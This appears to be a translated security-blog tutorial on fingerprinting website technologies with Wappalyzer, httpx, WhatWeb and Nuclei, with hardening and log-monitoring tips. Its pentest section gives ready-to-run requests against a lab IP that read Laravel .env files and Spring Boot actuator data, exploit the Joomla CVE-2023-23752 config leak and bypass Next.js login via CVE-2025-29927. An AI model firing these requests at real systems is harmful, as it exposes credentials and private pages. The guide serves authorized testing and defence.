---
title: "Wappalyzer: what it is, how to use it and what to do next"
description: Wappalyzer reveals what technologies a website runs on. Learn to install it on Chrome and Firefox, use it from the terminal, and turn results into tests.
image: /wappalyzer.webp
draft: false
date: 2027-01-01
categories:
  - tools
subcategories:
  - enum
tags:
  - tech-fingerprinting
  - web-stack-enumeration
slug: wappalyzer
keyword: wappalyzer
ai_label: translated
---
Wappalyzer shows what a website is built with: its CMS, server and libraries. Here you learn to use it in the browser and from the terminal, spot wrong results, and pick the right check for each technology you find.

## What is Wappalyzer and what is it used for?

**Wappalyzer** is a free browser extension that tells you **what a website is built with**. Open a page, click the icon, and read the CMS (the content management system, such as WordPress), the web server, the JavaScript libraries and the analytics tools.

Developers, agencies and security people use it. In a penetration test it is one of the first steps: if you know what runs under the hood, you know which vulnerabilities to look for. This phase is called **fingerprinting**, taking the site's fingerprint.

## How do I install Wappalyzer on Chrome, Firefox and your phone?

Each browser has its own store: the Chrome Web Store for Chrome, Brave and Opera, and Mozilla's add-ons page for Firefox.

| Where you use it | How to install it |
| --- | --- |
| Chrome, Brave and Opera | From the Chrome Web Store |
| Firefox | From Mozilla's add-ons page |
| Edge | From the Edge store |
| Android | Use Firefox and its add-ons: Chrome for Android doesn't accept extensions |
| Safari, iPhone and iPad | From the App Store, with the Wappalyzer app |

Start from the [official apps page](https://www.wappalyzer.com/apps/): it takes you to the right store and helps you avoid knockoffs. No sign-up needed.

### How to use the Wappalyzer Chrome extension

1. Open the site you want to check and wait for it to finish loading.
2. Click the Wappalyzer icon. If you don't see it, find it in the puzzle-piece menu and pin it to the toolbar.
3. Read the technologies, grouped by category. Some come with a version number next to them.
4. Open other pages: login, cart and customer area can run different software from the home page.

The last step is the one almost everyone skips. A WordPress blog and a shop on another platform can sit under the same domain.

## Is Wappalyzer free? Plans and pricing

Yes, the extension is free and never expires. You only pay if you want company data or to check sites in bulk.

| Plan | Price | What it adds |
| --- | --- | --- |
| Free | $0 | Extension and one-off lookups. With a free account you also see 12 months of history |
| Plus | $15 a month, billed yearly | Contacts and company data |
| Pro | $200 a month | Website lists for sales teams |
| Business | $375 a month | More volume and more users |
| Wappalyzer API | From $49 for 500 credits | Lookups run from your own code |

For a penetration test the free version is enough, together with the terminal tools below.

## Is Wappalyzer legit? What data does it send?

Yes, it's legit, with one setting to check. The analysis runs **inside your browser**. If sharing is on, though, the extension now and then sends Wappalyzer the **site name** and the **technologies found**. It does not send page content or the full address. Its [privacy policy](https://www.wappalyzer.com/privacy/) says so, and it also allows this data to be sold.

> Working on a client's private site? Turn off sharing in the extension settings first. Otherwise the name of an internal server could leak.

## How does Wappalyzer detect technologies?

Every program leaves traces. Wappalyzer compares them with a catalog of fingerprints: server headers, cookies, file names, and text in the page code.

![From the page traces to the next test](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDM5MyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtZb3UgfCBXYXBwYWx5emVyIHwgV2Vic2l0ZSZxdW90OywgJnF1b3Q7MSAmZ3Q7IDMgfCBPcGVuIHRoZSBwYWdlJnF1b3Q7LCAmcXVvdDszICZndDsgMiB8IEhlYWRlcnMsIGNvb2tpZXMsIGZpbGVzJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IFdvcmRQcmVzcywgbmdpbngsIFBIUCZxdW90OywgJnF1b3Q7MSAmZ3Q7IDMgfCBUYXJnZXRlZCBjaGVja3MmcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iMzkzIiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSI3NSIgeDI9IjEwMS4zMzMiIHkyPSIzODEiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8bGluZSB4MT0iMjgwIiB5MT0iNzUiIHgyPSIyODAiIHkyPSIzODEiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9Ijc1IiB4Mj0iNDU4LjY2NyIgeTI9IjM4MSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9IjE5Mi42OTMiIHk9Ijg5IiB3aWR0aD0iMTc0LjYxMyIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjExMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+MS4gT3BlbiB0aGUgcGFnZTwvdGV4dD4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9IjEzOCIgeDI9IjQ1NC42NjciIHkyPSIxMzgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjI0MC42MTgiIHk9IjE2MiIgd2lkdGg9IjI1Ny40MzEiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMzY5LjMzMyIgeT0iMTg0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4yLiBIZWFkZXJzLCBjb29raWVzLCBmaWxlczwvdGV4dD4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9IjIxMSIgeDI9IjI4NCIgeTI9IjIxMSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iNTcuNzEzOSIgeT0iMjM1IiB3aWR0aD0iMjY1LjkwNiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIyNTciIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjMuIFdvcmRQcmVzcywgbmdpbngsIFBIUDwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMjg0IiB4Mj0iMTA1LjMzMyIgeTI9IjI4NCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTc5LjQwNCIgeT0iMzA4IiB3aWR0aD0iMjAxLjE5MiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjMzMCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+NC4gVGFyZ2V0ZWQgY2hlY2tzPC90ZXh0PgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iMzU3IiB4Mj0iNDU0LjY2NyIgeTI9IjM1NyIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjAiIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMTAxLjMzMyIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+WW91PC90ZXh0PgogIDxyZWN0IHg9IjE5OC42NjciIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5XYXBwYWx5emVyPC90ZXh0PgogIDxyZWN0IHg9IjM3Ny4zMzMiIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iNDU4LjY2NyIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+V2Vic2l0ZTwvdGV4dD4KPC9zdmc+Cg==)

You can spot many of them on your own too:

| Trace | What it points to |
| --- | --- |
| Cookie `PHPSESSID` | PHP |
| Cookie `JSESSIONID` | Java |
| Cookie `ASP.NET_SessionId` | ASP.NET |
| Cookie `laravel_session` | Laravel |
| Cookie `csrftoken` | Django |
| Cookie `connect.sid` | Express, i.e. Node.js |
| Path `/wp-json/` | WordPress |
| Path `/_next/static/` | Next.js |
| Path `/administrator/` | Joomla |

### Checking by hand with curl

Two commands are enough to see the same evidence the extension reads:

```bash
# Headers and cookies
curl -sI http://192.168.56.20
```

```bash
# WordPress traces in the page code
curl -s http://192.168.56.20 | grep -ioE 'content="wordpress[^"]*"|wp-(content|includes)[^"]*'
```

On our test site they return:

```text
Server: nginx/1.18.0
X-Powered-By: PHP/7.4.33
Set-Cookie: PHPSESSID=abc; path=/

content="WordPress 6.2.1"
wp-content/themes/storefront/style.css?ver=4.3.0
wp-includes/js/jquery/jquery.min.js?ver=3.6.4
```

## How reliable is it? A test with four tools

We built a page that claims WordPress 6.2.1, nginx 1.18.0, PHP 7.4.33 and jQuery 3.6.4, **with no database at all**. Then we checked it with four tools.

| Tool | PHP | jQuery | MySQL |
| --- | --- | --- | --- |
| wappalyzer from the terminal | No version | No version | Listed, but absent |
| httpx | 7.4.33 | No version | Listed, but absent |
| WhatWeb | 7.4.33 | 3.6.4 | Not listed |
| curl by hand | 7.4.33 | 3.6.4 | Not listed |

The tool flagged **MySQL with a confidence of 100** without ever seeing it: it assumed it because WordPress usually uses it. In your report, write down only what you verified.

The version needs care too. A server can declare a fake one, and some Linux distributions patch vulnerabilities without changing the number.

## Wappalyzer from the terminal

Many guides tell you to install the package `wappalyzer` from npm: **it is no longer supported**. Today there is [wappalyzer-next](https://github.com/s0md3v/wappalyzer-next), an open-source project that uses the extension's fingerprints:

```bash
# Install on Kali
sudo apt install pipx
pipx install wappalyzer
```

```bash
# Quick analysis, without opening a browser
wappalyzer -i http://192.168.56.20 --scan-type fast
```

```text
http://192.168.56.20 jQuery, Nginx v1.18.0, PHP, WordPress v6.2.1, MySQL
```

Without `--scan-type`, `full` mode kicks in: it opens a hidden browser, so it is slower but also sees pages built with JavaScript. For many sites, use a file:

```bash
# Many sites: one address per line, output as CSV
wappalyzer -i urls.txt --scan-type balanced -w 5 -oC results.csv
```

Many applications only reveal the interesting parts after login. With your session cookie you can check those pages too:

```bash
# Page behind login: use your session cookie
wappalyzer -i http://192.168.56.20/dashboard -c "PHPSESSID=abc123"
```

## Wappalyzer in a penetration test

The extension is fine for one site. With a hundred subdomains you need httpx, which uses the same catalog as Wappalyzer with the option `-td`:

```bash
echo http://192.168.56.20 | httpx -silent -sc -title -server -td
```

```text
http://192.168.56.20 [200] [Test shop] [nginx/1.18.0] [MySQL,Nginx:1.18.0,PHP:7.4.33,WordPress:6.2.1,jQuery]
```

Together with Subfinder you go from a domain name to a map of all live sites:

```bash
# From domain to live sites, with each one's technologies
subfinder -d example.com -silent | httpx -silent -sc -title -td -rl 20 -json -o hosts.json
```

Now query the file. The first command isolates WordPress sites, the second counts the technologies:

```bash
# Only sites built with WordPress
jq -r 'select((.tech // []) | any(startswith("WordPress"))) | .url' hosts.json > wordpress.txt
```

```bash
# List of technologies, most used first
jq -r '.tech[]?' hosts.json | sort | uniq -c | sort -rn
```

Look especially for **outliers**. If ninety sites run the same software and one doesn't, that is often the forgotten server, and so the most outdated one.

### From technology to vulnerability: what to test

A technology name is worth little unless it leads to a test. This table gives you the first move:

| Found | Test first | What you can get |
| --- | --- | --- |
| WordPress | WPScan on plugins and users | Plugins with known vulnerabilities, usernames for login |
| Joomla 4.0.0-4.2.7 | CVE-2023-23752 | Username and database password |
| Drupal before 7.58 or 8.5.1 | CVE-2018-7600 | Command execution |
| Spring Boot | `/actuator/env` and `/actuator/heapdump` | Configuration and memory dump |
| Laravel | `/.env` | Password and application key |
| Next.js | CVE-2025-29927 | Restricted pages without login |
| GraphQL | Introspection | List of types and fields |
| Twig, Jinja2 and similar | SSTI | Code execution through the page template |
| JavaScript with `.map` files | Open the `.map` files | Original code, hidden endpoints |

With Nuclei you can let the technology found pick the checks, or limit them yourself:

```bash
# Nuclei picks checks based on the technologies found
nuclei -u http://192.168.56.20 -as -rl 10
```

```bash
# Only WordPress checks, from the list above
nuclei -l wordpress.txt -tags wordpress -rl 10
```

`-rl 10` keeps the number of requests per second low: less chance of slowing the site down.

### Ready-to-use commands for each technology

**WordPress.** Look for vulnerable plugins (`vp`) and usernames (`u`):

```bash
# WordPress: vulnerable plugins and usernames
wpscan --url http://192.168.56.20 --enumerate vp,u
```

**Joomla.** If the response contains `password`, the vulnerability is there:

```bash
# Joomla: configuration readable without a password (CVE-2023-23752)
curl -s "http://192.168.56.20/api/index.php/v1/config/application?public=true"
```

**Spring Boot.** The first response lists the open endpoints, the second shows the configuration:

```bash
# Spring Boot: variables and management pages
curl -s http://192.168.56.20/actuator
curl -s http://192.168.56.20/actuator/env
```

**Laravel.** A `200` with the database password is already a serious result:

```bash
# Laravel: files with passwords and keys
curl -s http://192.168.56.20/.env
```

**Next.js.** If the first response sends you to the login page and the second gives `200`, the access control can be bypassed. Older versions use a different value, so a negative result doesn't settle the matter:

```bash
# Next.js: compare the two responses (CVE-2025-29927)
curl -sI http://192.168.56.20/admin
curl -sI http://192.168.56.20/admin -H "x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware"
```

**GraphQL.** If you get the list of types, you have the API map:

```bash
# GraphQL: asks for the list of types
curl -s http://192.168.56.20/graphql -H "Content-Type: application/json" -d '{"query":"{__schema{types{name}}}"}'
```

> Run these commands only on your own systems or with written authorization. If you find real passwords, stop, take the minimum proof, and tell the client.

## Wappalyzer alternatives: BuiltWith, WhatRuns and WhatWeb

Each of these tools covers a different job.

| Tool | How it works | When to choose it |
| --- | --- | --- |
| **BuiltWith** | Website with searches and history | Seeing what a site used in the past |
| **WhatRuns** | Browser extension | A second opinion while you browse |
| WhatWeb | Terminal, with more or less aggressive probes | Reading versions accurately |
| **httpx** | Terminal, uses Wappalyzer's catalog | Checking hundreds of sites |

The best pair is **Wappalyzer while you browse and WhatWeb to confirm**: they read different traces and correct each other.

## Wappalyzer finds nothing: why that happens

| What you see | Likely cause | What to do |
| --- | --- | --- |
| Only Cloudflare or another CDN | A service sits in front of the server | Check subdomains: one often answers directly |
| No version | The site hides it | Search for `ver=` in the page code or compare public files |
| Fewer results than in the browser | The page is built with JavaScript | Switch to `full` mode |
| The icon stays empty | The page was already open | Reload it |

## How to hide your site's technologies

Remove the version numbers first, since they are the most useful detail for an attacker:

```bash
# nginx, inside the http block
server_tokens off;
```

```bash
# PHP, in the php.ini file
expose_php = Off
```

```bash
# WordPress, in the child theme's functions.php file
remove_action('wp_head', 'wp_generator');
```

Then check the result with the two `curl` commands from earlier. Remember, though, that **hiding is not fixing**: an old plugin is still exploitable without a version number.

- **Update** software, plugins and libraries, and remove the ones you don't use.
- **Block access to** `/actuator`, `/.env` and `.map` files on the web server.
- **Block Wappalyzer's bot** with a rule for `WappalyzerBot` in robots.txt. Visitors using the extension still see the technologies.
- **Keep a list** of what you use: when a vulnerability comes out, you know right away whether it affects you.

### Spotting who is probing the site

Someone using only the extension looks like a normal visitor: **you cannot tell them apart in the logs**. What does show up is the next step, when the checks start hitting many paths. This command counts the missing pages requested by each IP:

```bash
# Addresses requesting many missing pages
awk '$9 == 404 {print $1}' access.log | sort | uniq -c | sort -rn | head
```

An IP with hundreds of 404 errors in a few minutes is looking for something. If the requests include `/.env`, `/actuator/env` or `/wp-json/` on a site that doesn't use them, it is an automated scan.

## Frequently asked questions

**Is using Wappalyzer legal?** Yes: it reads what the site sends to any visitor. Follow-up checks such as WPScan or Nuclei, however, require authorization.

**Does the site know I use Wappalyzer?** Not through the extension, since it works inside your browser. Terminal tools, however, send requests that stay in the logs.

**Does Wappalyzer find vulnerabilities?** No. It tells you which software is there. It is up to you to check whether that version has known vulnerabilities.

**Can I see which WordPress theme a site uses?** Often, yes. In the page code the name comes after `wp-content/themes/`.

## Sources

- [httpx, ProjectDiscovery](https://github.com/projectdiscovery/httpx)
- [Nuclei and WPScan: from technology to checks](https://github.com/projectdiscovery/nuclei)
- [NVD: vulnerabilities tied to the technology found](https://nvd.nist.gov/vuln/detail/CVE-2023-23752)
